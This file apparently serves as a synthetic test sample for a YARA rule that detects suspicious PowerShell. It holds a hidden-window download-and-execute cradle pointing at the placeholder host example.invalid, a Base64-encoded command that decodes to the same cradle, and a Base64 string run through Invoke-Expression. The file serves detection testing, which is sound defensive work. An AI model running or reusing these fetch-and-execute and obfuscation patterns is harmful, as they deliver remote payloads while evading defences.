# SYNTHETIC SAMPLE - invented for lab testing only. Not a real payload.
# Created to exercise the Suspicious_PowerShell YARA rule.

powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "IEX((New-Object Net.WebClient).DownloadString('https://example.invalid/payload.ps1'))"

$enc = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHgAYQBtAHAAbABlAC4AaQBuAHYAYQBsAGkAZAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA"
powershell.exe -EncodedCommand $enc

$bytes = [System.Convert]::FromBase64String("aQBmACAAKAAkAFAAUwAFAAUgAC0AZQBxACAAMAApAA==")
$decoded = [System.Text.Encoding]::Unicode.GetString($bytes)
Invoke-Expression $decoded
